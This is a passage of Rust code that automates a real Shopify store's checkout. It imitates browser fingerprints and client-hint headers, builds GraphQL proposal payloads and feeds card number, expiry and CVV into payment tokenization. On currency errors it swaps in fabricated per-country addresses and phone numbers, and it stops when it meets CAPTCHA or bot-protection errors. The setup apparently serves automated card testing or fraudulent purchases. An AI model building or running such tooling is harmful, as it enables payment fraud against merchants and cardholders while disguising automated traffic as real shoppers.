            if let Some(platform) = &self.sec_ch_ua_platform {
                set_header(headers, "sec-ch-ua-platform", platform)?;
            }
        } else {
            let _ = headers.remove("sec-ch-ua");
            let _ = headers.remove("sec-ch-ua-mobile");
            let _ = headers.remove("sec-ch-ua-platform");
        }
        Ok(())
    }

    pub fn apply_generic_headers(&self, headers: &mut HeaderMap) -> Result<()> {
        self.apply_to_headers(headers, &self.accept_language)
    }

    pub fn apply_checkout_headers(&self, headers: &mut HeaderMap) -> Result<()> {
        self.apply_to_headers(headers, &self.checkout_accept_language)
    }

    /// Apply only User-Agent + generic Accept-Language for endpoints observed
    /// without client hints (e.g. `17-hcaptcha-api`). Removes stale hints.
    pub fn apply_user_agent_language(&self, headers: &mut HeaderMap) -> Result<()> {
        self.validate()?;
        set_header(headers, "user-agent", &self.user_agent)?;
        set_header(headers, "accept-language", &self.accept_language)?;
        let _ = headers.remove("sec-ch-ua");
        let _ = headers.remove("sec-ch-ua-mobile");
        let _ = headers.remove("sec-ch-ua-platform");
        Ok(())
    }
}

/// Only observed marketing consent enum values from the captures.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum MarketingConsentState {
    Declined,
    PartiallyGranted,
}

impl MarketingConsentState {
    pub fn as_str(self) -> &'static str {
        match self {
            MarketingConsentState::Declined => "DECLINED",
            MarketingConsentState::PartiallyGranted => "PARTIALLY_GRANTED",
        }
    }

    pub fn parse(value: &str) -> Option<Self> {
        match value {
            "DECLINED" => Some(MarketingConsentState::Declined),
            "PARTIALLY_GRANTED" => Some(MarketingConsentState::PartiallyGranted),
            _ => None,
        }
    }
}

/// Controlled payload knobs limited to fields observed in the captures.
/// Defaults reproduce the exact baseline payloads (including stage-specific
/// consent state: `PARTIALLY_GRANTED` on BuyerIdentity, `DECLINED` elsewhere,
/// and `creditCardBin` included where observed).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PayloadOptions {
    pub include_approximate_postal_code: bool,
    /// `None` keeps the observed stage-specific baseline consent behavior.
    pub marketing_consent_state: Option<MarketingConsentState>,
    pub include_credit_card_bin: bool,
}

impl Default for PayloadOptions {
    fn default() -> Self {
        Self {
            include_approximate_postal_code: false,
            marketing_consent_state: None,
            include_credit_card_bin: true,
        }
    }
}

/// Typed placeholder values for the sanitized flow. All secrets/PII are
/// placeholders copied from the redacted capture; replace only in tests with
/// synthetic values.
#[derive(Debug, Clone)]
pub struct FlowContext {
    pub site: String,
    pub site_origin: String,
    pub shop_domain: String,
    pub product_handle: String,
    pub variant_id: String,
    pub product_id: String,
    pub section_id: String,
    pub stable_id: String,
    pub checkout_id: String,
    pub checkout_token_param: String,
    pub rctx: String,
    pub session_token: String,
    pub queue_token: String,
    pub checkout_build_id: String,
    pub cookie: String,
    pub pci_host: String,
    pub pci_build_segment: String,
    pub identification_signature: String,
    pub payment_session_scope: String,
    pub vault_session_id: String,
    pub delivery_handle: String,
    pub signed_handle: String,
    pub payment_method_identifier: String,
    /// Recovery value captured from `paymentFlexibilityPaymentTermsTemplate.id`
    /// or `paymentFlexibilityTermsId` (JSON/HTML).
    pub payment_flexibility_terms_id: Option<String>,
    /// Recovery value captured from `transformerFingerprintV2`.
    pub transformer_fingerprint_v2: Option<String>,
    /// Recovery value captured from proposal `result.checkpointData`.
    pub checkpoint_data: Option<String>,
    /// Set by submit TAX_NEW_TAX_MUST_BE_ACCEPTED recovery so the additive
    /// ap.py submit body sends a concrete taxes term instead of `{"any":true}`.
    pub use_explicit_submit_taxes: bool,
    pub card_bin: String,
    pub fingerprint_id: String,
    pub email: String,
    pub phone: String,
    pub phone_country_code: String,
    pub address1: String,
    pub city: String,
    pub postal_code: String,
    pub first_name: String,
    pub last_name: String,
    pub zone_code: String,
    pub country_code: String,
    pub currency: String,
    /// Selected product requires physical delivery (default matches Minky 2 Pack).
    pub requires_shipping: bool,
    /// Expected merchandise line amount for proposal/submit payloads.
    pub merchandise_amount: String,
    /// Expected delivery amount once shipping has been negotiated.
    pub shipping_amount: String,
    /// Expected tax-included amount for pre-shipping proposal stages.
    pub tax_initial_amount: String,
    /// Expected tax-included amount after shipping negotiation.
    pub tax_amount: String,
    /// Whether negotiated prices include tax (VAT-inclusive baseline true).
    pub taxes_included: bool,
    /// Expected order total after shipping negotiation.
    pub total_amount: String,
    pub attempt_token: String,
    pub receipt_id: String,
    pub analytics_page_id: String,
    pub atlas_session_token: String,
    pub prelude_sdk_key: String,
    pub prelude_dispatch_id: String,
    pub prelude_request_date: String,
    pub atlas_client_request_id: String,
    /// Coherent browser fingerprint/header profile. A profile swap is ONE
    /// condition and updates all dependent headers together.
    pub device_profile: DeviceProfile,
    /// Controlled payload variations; default preserves observed baseline.
    pub payload_options: PayloadOptions,
}

impl Default for FlowContext {
    fn default() -> Self {
        Self {
            site: "https://minky.com".to_string(),
            site_origin: "https://minky.com/".to_string(),
            shop_domain: "0f1c61-99.myshopify.com".to_string(),
            product_handle: "minky-mop-and-broom-holder-2-pack".to_string(),
            variant_id: "57689854837060".to_string(),
            product_id: "15778794635588".to_string(),
            section_id: "template--26092611895620__main".to_string(),
            stable_id: "1a172759-7eb8-4873-9331-38bb5b1b2fb3".to_string(),
            checkout_id: "<REDACTED_CHECKOUT_ID>".to_string(),
            checkout_token_param: "<REDACTED_TOKEN>".to_string(),
            rctx: "<REDACTED_TOKEN>".to_string(),
            session_token: "<REDACTED_TOKEN>".to_string(),
            queue_token: "<REDACTED_TOKEN>".to_string(),
            checkout_build_id: "ad7d81682d543a577cb20584107fda4b1e16d02c".to_string(),
            cookie: "<REDACTED_COOKIE>".to_string(),
            pci_host: "checkout.pci.shopifyinc.com".to_string(),
            pci_build_segment: "f128f5f".to_string(),
            identification_signature: "<REDACTED_TOKEN>".to_string(),
            payment_session_scope: "<REDACTED_TOKEN>".to_string(),
            vault_session_id: "<REDACTED_VAULT_SESSION_ID>".to_string(),
            delivery_handle: "b3321f80e052be3d772a118a11e20761-d769c252f630516186bb7a7207b574cd"
                .to_string(),
            signed_handle: "<REDACTED_SIGNED_HANDLE>".to_string(),
            payment_method_identifier: "bcfeb4d18c53f3836e15ca1366078dd4".to_string(),
            payment_flexibility_terms_id: None,
            transformer_fingerprint_v2: None,
            checkpoint_data: None,
            use_explicit_submit_taxes: false,
            card_bin: "<REDACTED_CARD_BIN>".to_string(),
            fingerprint_id: "<REDACTED_FINGERPRINT_ID>".to_string(),
            email: "<REDACTED_EMAIL>".to_string(),
            phone: "<REDACTED_PHONE>".to_string(),
            phone_country_code: "<REDACTED_PHONE>".to_string(),
            address1: "<REDACTED_ADDRESS>".to_string(),
            city: "<REDACTED_CITY>".to_string(),
            postal_code: "<REDACTED_POSTCODE>".to_string(),
            first_name: "<REDACTED_NAME>".to_string(),
            last_name: "<REDACTED_NAME>".to_string(),
            zone_code: "ENG".to_string(),
            country_code: "GB".to_string(),
            currency: "GBP".to_string(),
            requires_shipping: true,
            merchandise_amount: "7.00".to_string(),
            shipping_amount: "4.95".to_string(),
            tax_initial_amount: "1.17".to_string(),
            tax_amount: "1.99".to_string(),
            taxes_included: true,
            total_amount: "11.95".to_string(),
            attempt_token: "<REDACTED_TOKEN>".to_string(),
            receipt_id: "gid://shopify/ProcessedReceipt/53d0c03770db1e6e6a21ff5d3b6cacfd"
                .to_string(),
            analytics_page_id: "423e8f5a-2b59-4e79-ac40-5bff941067b2".to_string(),
            atlas_session_token: "<REDACTED_TOKEN>".to_string(),
            prelude_sdk_key: "<REDACTED_TOKEN>".to_string(),
            prelude_dispatch_id: "01a28d58-3812-7042-bae2-7236514d88cd".to_string(),
            prelude_request_date: "2026-12-19T08:08:18.774Z".to_string(),
            atlas_client_request_id: "b3321f80e052be3d772a118a11e20761".to_string(),
            device_profile: DeviceProfile::baseline(),
            payload_options: PayloadOptions::default(),
        }
    }
}

impl FlowContext {
    /// Replace this context's device profile after validating coherence.
    pub fn apply_device_profile(&mut self, profile: DeviceProfile) -> Result<()> {
        profile.validate()?;
        self.device_profile = profile;
        Ok(())
    }

    /// Builder-style profile swap.
    pub fn with_device_profile(mut self, profile: DeviceProfile) -> Result<Self> {
        self.apply_device_profile(profile)?;
        Ok(self)
    }

    /// Checkout document URL used as `referer` on GraphQL/accelerated calls.
    pub fn checkout_referer(&self) -> String {
        format!(
            "{}/checkouts/cn/{}/en-gb?_r={}&auto_redirect=false&edge_redirect=true&rctx={}&skip_shop_pay=true",
            self.site,
            self.checkout_id,
            self.checkout_token_param,
            self.rctx
        )
    }

    pub fn product_url(&self) -> String {
        format!("{}/products/{}", self.site, self.product_handle)
    }

    pub fn pci_base_url(&self) -> String {
        format!("https://{}/build/{}", self.pci_host, self.pci_build_segment)
    }

    /// Host portion of `ctx.site` (lowercased), or empty when unparseable.
    pub fn site_host(&self) -> String {
        site_host_from_str(&self.site).unwrap_or_default()
    }

    /// Non-placeholder payment session scope, falling back to the site host.
    pub fn payment_session_scope_or_host(&self) -> String {
        resolve_payment_session_scope(&self.payment_session_scope, None, &self.site)
    }
}

fn site_host_from_str(site: &str) -> Option<String> {
    let trimmed = site.trim();
    if trimmed.is_empty() {
        return None;
    }
    let candidate = if trimmed.contains("://") {
        trimmed.to_string()
    } else {
        format!("https://{trimmed}")
    };
    Url::parse(&candidate)
        .ok()
        .and_then(|url| url.host_str().map(|host| host.to_ascii_lowercase()))
        .filter(|host| !host.is_empty())
}

/// Resolve `payment_session_scope` for PCI `/sessions` tokenization. Never
/// returns a placeholder: captured vault domain wins, then a real captured
/// scope, then the host parsed from `site`.
pub fn resolve_payment_session_scope(
    scope: &str,
    vault_domain: Option<&str>,
    site: &str,
) -> String {
    if let Some(domain) = vault_domain {
        let trimmed = domain.trim();
        if !is_placeholder_value(trimmed) {
            let normalized = normalize_vault_domain(trimmed);
            if !normalized.is_empty() {
                return normalized;
            }
        }
    }
    let trimmed_scope = scope.trim();
    if !is_placeholder_value(trimmed_scope) {
        return trimmed_scope.to_string();
    }
    site_host_from_str(site).unwrap_or_default()
}

/// Free-function form of [`FlowContext::payment_session_scope_or_host`].
pub fn payment_session_scope_or_host(ctx: &FlowContext) -> String {
    ctx.payment_session_scope_or_host()
}

/// Typed cardholder data placeholders for `/sessions` (`14-*`).
#[derive(Debug, Clone)]
pub struct CardInput {
    pub number: String,
    pub month: String,
    pub year: String,
    pub verification_value: String,
    pub name: String,
}

impl Default for CardInput {
    fn default() -> Self {
        Self {
            number: "<REDACTED_PAN>".to_string(),
            month: "<REDACTED_EXPIRY>".to_string(),
            year: "<REDACTED_EXPIRY>".to_string(),
            verification_value: "<REDACTED_CVV>".to_string(),
            name: "<REDACTED_NAME>".to_string(),
        }
    }
}

/// Representative sanitized Proposal bodies from the capture.
#[derive(Debug, Clone, Copy)]
pub enum ProposalStage {
    /// `05-proposal-initial.curl.txt` (reqid 1408).
    Initial,
    /// `09-proposal-buyer-identity.curl.txt` (reqid 1678).
    BuyerIdentity,
    /// `10-proposal-address.curl.txt` (reqid 1721).
    Address,
    /// `12-proposal-shipping-method.curl.txt` (reqid 1819).
    ShippingMethod,
    /// `13-proposal-shipping-confirm.curl.txt` (reqid 1840).
    ShippingConfirm,
}

/// Gzip-compress raw bytes for request bodies.
pub fn gzip_bytes(raw: &[u8]) -> Result<Vec<u8>> {
    let mut encoder = GzEncoder::new(Vec::new(), Compression::default());
    encoder.write_all(raw)?;
    Ok(encoder.finish()?)
}

/// Deflate-compress raw bytes (observed on Prelude signals, `08-*`).
pub fn deflate_bytes(raw: &[u8]) -> Result<Vec<u8>> {
    let mut encoder = DeflateEncoder::new(Vec::new(), Compression::default());
    encoder.write_all(raw)?;
    Ok(encoder.finish()?)
}

/// Serialize JSON to bytes for request bodies.
pub fn json_body(value: &Value) -> Result<Vec<u8>> {
    Ok(serde_json::to_vec(value)?)
}

/// Serialize JSON and gzip it for Proposal/Submit persisted requests.
pub fn gzip_json_body(value: &Value) -> Result<Vec<u8>> {
    let raw = json_body(value)?;
    gzip_bytes(&raw)
}

fn set_header(headers: &mut HeaderMap, name: &str, value: &str) -> Result<()> {
    headers.insert(
        HeaderName::from_bytes(name.as_bytes())?,
        HeaderValue::from_str(value)?,
    );
    Ok(())
}

fn browser_base_headers(
    headers: &mut HeaderMap,
    ctx: &FlowContext,
    accept_language: &str,
) -> Result<()> {
    ctx.device_profile
        .apply_to_headers(headers, accept_language)?;
    set_header(headers, "accept-encoding", "gzip, deflate, br, zstd")?;
    set_header(headers, "cookie", &ctx.cookie)?;
    Ok(())
}

fn checkout_document_headers(ctx: &FlowContext, gzip: bool) -> Result<HeaderMap> {
    let mut headers = HeaderMap::new();
    browser_base_headers(
        &mut headers,
        ctx,
        &ctx.device_profile.checkout_accept_language,
    )?;
    set_header(&mut headers, "accept", "application/json")?;
    set_header(&mut headers, "content-type", "application/json")?;
    set_header(&mut headers, "origin", &ctx.site_origin)?;
    set_header(&mut headers, "referer", &ctx.checkout_referer())?;
    set_header(
        &mut headers,
        "x-checkout-web-build-id",
        &ctx.checkout_build_id,
    )?;
    set_header(&mut headers, "x-checkout-web-deploy-stage", "production")?;
    set_header(&mut headers, "x-checkout-web-source-id", &ctx.checkout_id)?;
    set_header(&mut headers, "x-checkout-web-server-rendering", "yes")?;
    set_header(&mut headers, "x-checkout-web-server-handling", "fast")?;
    set_header(&mut headers, "shopify-checkout-client", "checkout-web/1.0")?;
    set_header(
        &mut headers,
        "shopify-checkout-source",
        &format!("id=\"{}\", type=\"cn\"", ctx.checkout_id),
    )?;
    set_header(
        &mut headers,
        "x-checkout-one-session-token",
        &ctx.session_token,
    )?;
    set_header(&mut headers, "sec-fetch-dest", "empty")?;
    set_header(&mut headers, "sec-fetch-mode", "cors")?;
    set_header(&mut headers, "sec-fetch-site", "same-origin")?;
    set_header(&mut headers, "priority", "u=1, i")?;
    if gzip {
        set_header(&mut headers, "content-encoding", "gzip")?;
    }
    Ok(headers)
}

fn merchandise_lines(ctx: &FlowContext) -> Value {
    json!([{
        "stableId": ctx.stable_id,
        "merchandise": {
            "productVariantReference": {
                "id": format!("gid://shopify/ProductVariantMerchandise/{}", ctx.variant_id),
                "variantId": format!("gid://shopify/ProductVariant/{}", ctx.variant_id),
                "properties": [],
                "sellingPlanId": null,
                "sellingPlanDigest": null,
            }
        },
        "quantity": {"items": {"value": 1}},
        "expectedTotalPrice": {"value": {"amount": ctx.merchandise_amount, "currencyCode": ctx.currency}},
        "lineComponentsSource": null,
        "lineComponents": [],
    }])
}

/// Build the proposal/submit taxes term. Tax-inclusive stores propose the
/// included amount only; tax-exclusive stores propose the tax on top.
fn taxes_term(amount: &str, currency: &str, taxes_included: bool) -> Value {
    if taxes_included {
        json!({
            "proposedAllocations": null,
            "proposedTotalAmount": null,
            "proposedTotalIncludedAmount": {
                "value": {"amount": amount, "currencyCode": currency}
            },
            "proposedMixedStateTotalAmount": null,
            "proposedExemptions": [],
        })
    } else {
        json!({
            "proposedAllocations": null,
            "proposedTotalAmount": {
                "value": {"amount": amount, "currencyCode": currency}
            },
            "proposedTotalIncludedAmount": null,
            "proposedMixedStateTotalAmount": null,
            "proposedExemptions": [],
        })
    }
}

// ---------------------------------------------------------------------------
// AP negotiation recovery (currency / delivery / session token)
// ---------------------------------------------------------------------------

/// Hard cap on total AP proposal attempts (shipping + delivery pairs).
pub const MAX_AP_PROPOSAL_ATTEMPTS: usize = 3;

/// Negotiation error codes that request a different presentment currency.
pub const AP_NEGOTIATION_CURRENCY_MISMATCH_CODES: [&str; 2] = [
    "BUYER_IDENTITY_PRESENTMENT_CURRENCY_DOES_NOT_MATCH",
    "BUYER_IDENTITY_CURRENCY_NOT_SUPPORTED_BY_SHOP",
];

/// Recovery action required after an AP Proposal response.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum ApProposalRecoveryAction {
    None,
    FixCurrency,
    RefreshToken,
    ReproposeDelivery,
    Fail,
}

impl ApProposalRecoveryAction {
    pub fn as_str(self) -> &'static str {
        match self {
            ApProposalRecoveryAction::None => "NONE",
            ApProposalRecoveryAction::FixCurrency => "FIX_CURRENCY",
            ApProposalRecoveryAction::RefreshToken => "REFRESH_TOKEN",
            ApProposalRecoveryAction::ReproposeDelivery => "REPROPOSE_DELIVERY",
            ApProposalRecoveryAction::Fail => "FAIL",
        }
    }
}

/// Extract safe machine-readable codes from a Proposal/Delivery/Submit
/// response (negotiate errors, submit errors, or top-level GraphQL errors).
pub fn extract_negotiation_error_codes(value: &Value) -> Vec<String> {
    let root = value.get("data").unwrap_or(value);
    let mut arrays: Vec<&Vec<Value>> = Vec::new();
    if let Some(errors) = root
        .get("session")
        .and_then(|session| session.get("negotiate"))
        .and_then(|negotiate| negotiate.get("errors"))
        .and_then(Value::as_array)
    {
        arrays.push(errors);
    }
    if let Some(errors) = root
        .get("negotiate")
        .and_then(|negotiate| negotiate.get("errors"))
        .and_then(Value::as_array)
    {
        arrays.push(errors);
    }
    if let Some(errors) = root
        .get("submitForCompletion")
        .and_then(|submit| submit.get("errors"))
        .and_then(Value::as_array)
    {
        arrays.push(errors);
    }
    if let Some(errors) = root.get("errors").and_then(Value::as_array) {
        arrays.push(errors);
    }
    if let Some(errors) = value.get("errors").and_then(Value::as_array) {
        arrays.push(errors);
    }
    let mut codes = Vec::new();
    for errors in arrays {
        for error in errors {
            if let Some(code) = extract_error_code_from_object(error) {
                let normalized = code.trim().to_ascii_uppercase();
                if !normalized.is_empty() && !codes.contains(&normalized) {
                    codes.push(normalized);
                }
            }
        }
    }
    codes
}

/// Classify AP Proposal error codes into the next recovery action.
pub fn classify_ap_proposal_recovery(codes: &[String]) -> ApProposalRecoveryAction {
    let normalized: Vec<String> = codes
        .iter()
        .map(|code| code.trim().to_ascii_uppercase())
        .filter(|code| !code.is_empty())
        .collect();
    if normalized.is_empty() {
        return ApProposalRecoveryAction::None;
    }
    if normalized
        .iter()
        .any(|code| AP_NEGOTIATION_CURRENCY_MISMATCH_CODES.contains(&code.as_str()))
    {
        return ApProposalRecoveryAction::FixCurrency;
    }
    if normalized
        .iter()
        .any(|code| code == "INVALID_SESSION_TOKEN")
    {
        return ApProposalRecoveryAction::RefreshToken;
    }
    if normalized.iter().any(|code| {
        matches!(
            code.as_str(),
            "DELIVERY_DELIVERY_LINE_DETAIL_CHANGED"
                | "PAYMENTS_TERMS_CHANGED"
                | "DELIVERY_STRATEGY_CONDITIONS_NOT_SATISFIED"
        )
    }) {
        return ApProposalRecoveryAction::ReproposeDelivery;
    }
    if normalized.iter().any(|code| {
        matches!(
            code.as_str(),
            "DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE"
                | "DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE_FOR_MERCHANDISE_LINE"
                | "DELIVERY_SELECT_DELIVERY_OPTION"
                | "MERCHANDISE_OUT_OF_STOCK"
                | "MERCHANDISE_NOT_ENOUGH_STOCK_AVAILABLE"
                | "CAPTCHA_REQUIRED"
                | "CHECKPOINT_REQUIRED"
                | "BOT_PROTECTION"
        )
    }) {
        return ApProposalRecoveryAction::Fail;
    }
    // Other negotiate errors (e.g. PAYMENTS_*_REQUIRED on the bare shipping
    // proposal) are transient and main.go keeps parsing the returned proposal.
    ApProposalRecoveryAction::None
}

/// True while another AP Proposal attempt is allowed within the retry cap.
pub fn ap_proposal_attempt_allowed(attempts_done: usize) -> bool {
    attempts_done < MAX_AP_PROPOSAL_ATTEMPTS
}

/// Collect `availablePresentmentCurrencies`-style lists from a response.
pub fn extract_available_presentment_currencies(value: &Value) -> Vec<String> {
    fn collect(value: &Value, out: &mut Vec<String>) {
        match value {
            Value::Object(map) => {
                for key in [
                    "availablePresentmentCurrencies",
                    "presentmentCurrencies",
                    "availableCurrencies",
                ] {
                    if let Some(items) = map.get(key).and_then(Value::as_array) {
                        for item in items {
                            let raw = item.as_str().map(str::to_string).or_else(|| {
                                ["currencyCode", "code", "currency"]
                                    .iter()
                                    .find_map(|field| {
                                        item.get(*field).and_then(Value::as_str).map(str::to_string)
                                    })
                            });
                            if let Some(raw) = raw {
                                let currency = raw.trim().to_ascii_uppercase();
                                if currency.len() == 3
                                    && currency.chars().all(|ch| ch.is_ascii_alphabetic())
                                    && !out.contains(&currency)
                                {
                                    out.push(currency);
                                }
                            }
                        }
                    }
                }
                for child in map.values() {
                    collect(child, out);
                }
            }
            Value::Array(items) => {
                for item in items {
                    collect(item, out);
                }
            }
            _ => {}
        }
    }
    let mut out = Vec::new();
    collect(value, &mut out);
    out
}

/// Currency -> default address country mapping (ap.py C2C).
pub fn currency_country_code(currency: &str) -> Option<&'static str> {
    match currency.trim().to_ascii_uppercase().as_str() {
        "USD" => Some("US"),
        "CAD" => Some("CA"),
        "INR" => Some("IN"),
        "AED" => Some("AE"),
        "HKD" => Some("HK"),
        "GBP" => Some("GB"),
        "CHF" => Some("CH"),
        "AUD" => Some("AU"),
        "EUR" => Some("DE"),
        "NZD" => Some("NZ"),
        "SGD" => Some("SG"),
        "MYR" => Some("MY"),
        "PHP" => Some("PH"),
        "THB" => Some("TH"),
        "ZAR" => Some("ZA"),
        "BRL" => Some("BR"),
        "MXN" => Some("MX"),
        "SEK" => Some("SE"),
        "NOK" => Some("NO"),
        "DKK" => Some("DK"),
        "JPY" => Some("JP"),
        "KRW" => Some("KR"),
        _ => None,
    }
}

/// Apply a synthetic default address for `country` to the flow context.
pub fn apply_country_address(ctx: &mut FlowContext, country: &str) {
    let cc = country.trim().to_ascii_uppercase();
    let (address1, city, postal, zone, phone) = match cc.as_str() {
        "GB" => ("221B Baker St", "London", "NW1 6XE", "ENG", "2079460123"),
        "CA" => ("88 Queen St W", "Toronto", "M5H 2M4", "ON", "4165550198"),
        "AU" => ("1 Martin Place", "Sydney", "2000", "NSW", "291234567"),
        "DE" => ("Unter den Linden 77", "Berlin", "10117", "BE", "3020450"),
        "JP" => ("2-1 Marunouchi", "Tokyo", "100-0005", "13", "332138888"),
        "IN" => ("12 MG Road", "Bengaluru", "560001", "KA", "8041234567"),
        "AE" => ("1 Sheikh Zayed Rd", "Dubai", "00000", "DU", "41234567"),
        "HK" => ("1 Queen's Road", "Hong Kong", "000000", "HK", "21234567"),
        "CH" => ("Bahnhofstrasse 1", "Zurich", "8001", "ZH", "441234567"),
        "NZ" => ("1 Queen St", "Auckland", "1010", "AUK", "91234567"),
        "SG" => ("1 Raffles Place", "Singapore", "048616", "SG", "61234567"),
        "MY" => ("1 Jalan Ampang", "Kuala Lumpur", "50450", "KL", "312345678"),
        "PH" => ("1 Ayala Ave", "Makati", "1226", "NCR", "28123456"),
        "TH" => ("1 Sukhumvit Rd", "Bangkok", "10110", "10", "21234567"),
        "ZA" => (
            "1 Commissioner St",
            "Johannesburg",
            "2001",
            "GP",
            "112345678",
        ),
        "BR" => (
            "Av Paulista 1000",
            "Sao Paulo",
            "01310-100",
            "SP",
            "1134567890",
        ),
        "MX" => ("Av Reforma 1", "Mexico City", "06000", "CMX", "5512345678"),
        "SE" => ("Kungsgatan 1", "Stockholm", "111 43", "AB", "812345678"),
        "NO" => ("Karl Johans gate 1", "Oslo", "0154", "03", "22123456"),
        "DK" => ("Strøget 1", "Copenhagen", "1160", "84", "33123456"),
        "KR" => ("1 Sejong-daero", "Seoul", "04526", "11", "212345678"),
        _ => ("350 Fifth Ave", "New York", "10118", "NY", "2125550100"),
    };
    let resolved = if cc.len() == 2 && cc.chars().all(|ch| ch.is_ascii_alphabetic()) {
        cc
    } else {
        "US".to_string()
    };
    ctx.address1 = address1.to_string();
    ctx.city = city.to_string();
    ctx.postal_code = postal.to_string();
    ctx.zone_code = zone.to_string();
    ctx.country_code = resolved.clone();
    ctx.phone = phone.to_string();
    ctx.phone_country_code = resolved;
}

fn clear_stale_delivery_state(ctx: &mut FlowContext) {
    ctx.delivery_handle.clear();
    ctx.signed_handle.clear();
}

/// Apply a repair for fixable AP Proposal errors (currency mismatch switches
/// currency + address country and resets amounts; stale delivery clears the
/// handle so the next iteration re-proposes shipping/delivery).
pub fn apply_ap_negotiation_fix(ctx: &mut FlowContext, response: &Value) -> bool {
    let codes = extract_negotiation_error_codes(response);
    match classify_ap_proposal_recovery(&codes) {
        ApProposalRecoveryAction::FixCurrency => {
            let Some(currency) = extract_available_presentment_currencies(response)
                .into_iter()
                .next()
            else {
                return false;
            };
            ctx.currency = currency.clone();
            if let Some(cc) = currency_country_code(&currency) {
                apply_country_address(ctx, cc);
            }
            ctx.shipping_amount = "0".to_string();
            ctx.tax_amount = "0".to_string();
            ctx.tax_initial_amount = "0".to_string();
            ctx.total_amount = "0.00".to_string();
            ctx.delivery_handle.clear();
            ctx.signed_handle.clear();
            ctx.payment_method_identifier.clear();
            true
        }
        ApProposalRecoveryAction::ReproposeDelivery => {
            clear_stale_delivery_state(ctx);
            true
        }
        _ => false,
    }
}

/// Build the sanitized Proposal variables for the requested stage.
pub fn proposal_variables(ctx: &FlowContext, stage: ProposalStage) -> Value {
    let supplied_address = matches!(
        stage,
        ProposalStage::Address | ProposalStage::ShippingMethod | ProposalStage::ShippingConfirm
    );
    let has_zone = matches!(
        stage,
        ProposalStage::ShippingMethod | ProposalStage::ShippingConfirm
    );
    let has_delivery_handle = has_zone;
    let has_bin = has_zone;
    let has_email = !matches!(stage, ProposalStage::Initial);
    let email_changed = matches!(stage, ProposalStage::BuyerIdentity);
    let baseline_consent_state = match stage {
        ProposalStage::BuyerIdentity => json!("PARTIALLY_GRANTED"),
        ProposalStage::Initial => json!(null),
        _ => json!("DECLINED"),
    };
    let consent_state = match ctx.payload_options.marketing_consent_state {
        Some(state) => json!(state.as_str()),
        None => baseline_consent_state,
    };
    let has_shop_pay_artifact =
        matches!(stage, ProposalStage::BuyerIdentity | ProposalStage::Address);
    let tax_amount = if has_zone {
        ctx.tax_amount.as_str()
    } else {
        ctx.tax_initial_amount.as_str()
    };

    let partial_street_address = if has_zone {
        json!({
            "address1": ctx.address1,
            "city": ctx.city,
            "countryCode": ctx.country_code,
            "postalCode": ctx.postal_code,
            "firstName": ctx.first_name,
            "lastName": ctx.last_name,
            "zoneCode": ctx.zone_code,
            "phone": ctx.phone,
            "oneTimeUse": false,
        })
    } else if supplied_address {
        json!({
            "address1": ctx.address1,
            "city": ctx.city,
            "countryCode": ctx.country_code,
            "postalCode": ctx.postal_code,
            "firstName": ctx.first_name,
            "lastName": ctx.last_name,
            "phone": ctx.phone,
            "oneTimeUse": false,
        })
    } else {
        json!({
            "address1": ctx.address1,
            "city": "",
            "countryCode": ctx.country_code,
            "lastName": ctx.last_name,
            "phone": ctx.phone,
            "oneTimeUse": false,
        })
    };
    // Preserve the observed destination nesting exactly.
    let destination = json!({ "partialStreetAddress": partial_street_address });

    let selected_delivery_strategy = if has_delivery_handle {
        json!({
            "deliveryStrategyByHandle": {
                "handle": ctx.delivery_handle,
                "customDeliveryRate": false,
            },
            "options": {},
        })
    } else {
        json!({
            "deliveryStrategyMatchingConditions": {
                "estimatedTimeInTransit": {"any": true},
                "shipments": {"any": true},
            },
            "options": {},
        })
    };

    let target_merchandise_lines = if has_delivery_handle {
        json!({"lines": [{"stableId": ctx.stable_id}]})
    } else {
        json!({"any": true})
    };

    let delivery_expected_total_price = if has_delivery_handle {
        json!({"value": {"amount": ctx.shipping_amount, "currencyCode": ctx.currency}})
    } else {
        json!({"any": true})
    };

    let delivery_expectation_lines = if has_delivery_handle {
        json!([{"signedHandle": ctx.signed_handle}])
    } else {
        json!([])
    };

    let mut billing_street_address = if supplied_address {
        json!({
            "address1": ctx.address1,
            "city": ctx.city,
            "countryCode": ctx.country_code,
            "postalCode": ctx.postal_code,
            "firstName": ctx.first_name,
            "lastName": ctx.last_name,
            "phone": ctx.phone,
        })
    } else {
        json!({
            "address1": ctx.address1,
            "city": "",
            "countryCode": ctx.country_code,
            "lastName": ctx.last_name,
            "phone": ctx.phone,
        })
    };
    if has_zone {
        billing_street_address["zoneCode"] = json!(ctx.zone_code);
    }

    let mut payment = json!({
        "totalAmount": {"any": true},
        "paymentLines": [],
        "billingAddress": {"streetAddress": billing_street_address},
        "allowStoreCredit": false,
    });
    if has_bin && ctx.payload_options.include_credit_card_bin {
        payment["creditCardBin"] = json!(ctx.card_bin);
    }

    let mut marketing_consent = Vec::new();
    if has_email {
        marketing_consent.push(json!({
            "email": {
                "consentState": consent_state,
                "value": ctx.email,
            }
        }));
    }

    let mut buyer_identity = json!({
        "customer": {
            "presentmentCurrency": ctx.currency,
            "countryCode": ctx.country_code,
        },
        "phoneCountryCode": ctx.phone_country_code,
        "marketingConsent": marketing_consent,
        "shopPayOptInPhone": {
            "countryCode": "GB",
        },
        "rememberMe": false,
    });
    if has_email {
        buyer_identity["email"] = json!(ctx.email);
        buyer_identity["emailChanged"] = json!(email_changed);
    }
    if has_zone {
        buyer_identity["shopPayOptInPhone"] = json!({
            "number": ctx.phone,
            "countryCode": "GB",
        });
    }

    let mut variables = serde_json::Map::new();
    variables.insert("queueToken".to_string(), json!(ctx.queue_token));
    variables.insert(
        "discounts".to_string(),
        json!({"lines": [], "acceptUnexpectedDiscounts": true}),
    );
    variables.insert(
        "delivery".to_string(),
        json!({
            "deliveryLines": [{
                "destination": destination,
                "selectedDeliveryStrategy": selected_delivery_strategy,
                "targetMerchandiseLines": target_merchandise_lines,
                "deliveryMethodTypes": ["SHIPPING", "LOCAL"],
                "expectedTotalPrice": delivery_expected_total_price,
                "destinationChanged": !has_delivery_handle,
            }],
            "noDeliveryRequired": [],
            "useProgressiveRates": false,
            "supportsSplitShipping": true,
        }),
    );
    variables.insert(
        "deliveryExpectations".to_string(),
        json!({"deliveryExpectationLines": delivery_expectation_lines}),
    );
    variables.insert(
        "merchandise".to_string(),
        json!({"merchandiseLines": merchandise_lines(ctx)}),
    );
